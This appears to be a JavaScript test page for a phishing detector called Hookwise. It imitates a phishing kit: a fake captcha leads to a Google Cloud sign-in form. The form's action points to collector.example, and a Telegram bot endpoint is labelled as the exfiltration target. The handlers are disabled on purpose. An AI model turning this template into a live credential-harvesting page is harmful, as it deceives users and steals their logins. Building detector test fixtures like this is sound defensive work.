// Mimics the structure of the real kit: an empty shell rendered by JS, a fake captcha first,
// the login form only afterwards. Every handler is inert.

// Present as text so Hookwise's script scan finds it (rule: exfil-in-code).
// The real kit posts stolen data here; this page never does.
const EXFIL_ENDPOINT = 'https://api.telegram.org/bot0:hookwise-test'

const root = document.getElementById('root')

function renderCaptcha() {
  root.innerHTML = `
    <div class="card">
      <h1>Google Cloud</h1>
      <p>Verify you are not a robot to view your invitation.</p>
      <button id="captcha" class="captcha">☐ I'm not a robot</button>
    </div>`
  document.getElementById('captcha').addEventListener('click', (e) => {
    e.target.textContent = '… verifying'
    setTimeout(renderLogin, 1500)
  })
}

function renderLogin() {
  // action points to another domain (rule: external-form-action); submit is cancelled below.
  root.innerHTML = `
    <form class="card" id="login" action="https://collector.example/submit" method="post">
      <h1>Sign in</h1>
      <p>Use your Google account to join the Google Cloud session.</p>
      <input type="email" name="email" placeholder="Email" autocomplete="username" />
      <input type="password" name="password" placeholder="Password" />
      <button type="submit">Next</button>
      <p class="hint">Test page: the form is not submitted.</p>
      <hr />
      <button type="button" id="simulate">Simulate exfiltration request</button>
      <p class="hint">Sends an empty request to ${EXFIL_ENDPOINT}/getMe (no form data) to test the network rule.</p>
    </form>`

  document.getElementById('login').addEventListener('submit', (e) => {
    e.preventDefault()
    e.target.querySelector('.hint').textContent = 'Not submitted: this is a Hookwise test page.'
  })
  document.getElementById('simulate').addEventListener('click', () => {
    // The fake token makes Telegram answer 401; only the request itself matters.
    void fetch(`${EXFIL_ENDPOINT}/getMe`, { mode: 'no-cors' }).catch(() => {})
  })
}

renderCaptcha()
